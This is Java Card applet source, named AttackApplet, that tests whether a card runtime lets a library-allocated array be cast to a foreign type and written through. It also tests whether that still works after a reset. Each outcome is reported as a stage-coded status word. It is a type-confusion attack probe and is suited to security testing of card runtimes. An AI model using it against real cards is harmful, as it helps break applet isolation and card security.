package rtkattack;

import javacard.framework.APDU;
import javacard.framework.Applet;
import javacard.framework.ISOException;
import javacard.framework.Util;
import rtklib.ArrayFactory;

public final class AttackApplet extends Applet {
  private Object saved;

  private AttackApplet() {
    register();
  }

  public static void install(byte[] buffer, short offset, byte length) {
    new AttackApplet();
  }

  private short probe() {
    short stage = 1;
    try {
      Object raw = ArrayFactory.create(true);
      if (raw == null) {
        return (short) 0x6E01;
      }
      stage = 2;
      U[] typed = (U[]) raw;
      stage = 3;
      U stored = new U();
      stage = 4;
      typed[0] = stored;
      stage = 5;
      U loaded = typed[0];
      if (loaded != stored) {
        return (short) 0x6E02;
      }
      stage = 6;
      return loaded instanceof U ? (short) 0xC303 : (short) 0x6E03;
    } catch (ClassCastException rejected) {
      return (short) (0x4C00 + stage);
    } catch (ArrayStoreException rejected) {
      return (short) (0xA500 + stage);
    } catch (SecurityException firewallOrFailure) {
      return (short) (0x5E00 + stage);
    }
  }

  // INS 0x31 keeps a library-allocated array in a persistent field;
  // INS 0x32, normally after a reset, casts and stores through it.
  private short probeSaved() {
    short stage = 1;
    try {
      U[] typed = (U[]) saved;
      stage = 2;
      U stored = new U();
      typed[0] = stored;
      stage = 3;
      return typed[0] == stored ? (short) 0xC303 : (short) 0x6E02;
    } catch (ClassCastException rejected) {
      return (short) (0x4C00 + stage);
    } catch (ArrayStoreException rejected) {
      return (short) (0xA500 + stage);
    } catch (SecurityException firewallOrFailure) {
      return (short) (0x5E00 + stage);
    }
  }

  public void process(APDU apdu) {
    byte[] buffer = apdu.getBuffer();
    if (buffer[0] == 0 && buffer[1] == (byte) 0xA4) {
      return;
    }
    short result;
    if (buffer[1] == 0x31) {
      saved = ArrayFactory.create(false);
      result = (short) 0x9000;
    } else if (buffer[1] == 0x32) {
      result = probeSaved();
    } else if (buffer[1] == 0x30) {
      result = probe();
    } else {
      ISOException.throwIt((short) 0x6D00);
      return;
    }
    Util.setShort(buffer, (short) 0, result);
    apdu.setOutgoingAndSend((short) 0, (short) 2);
  }
}
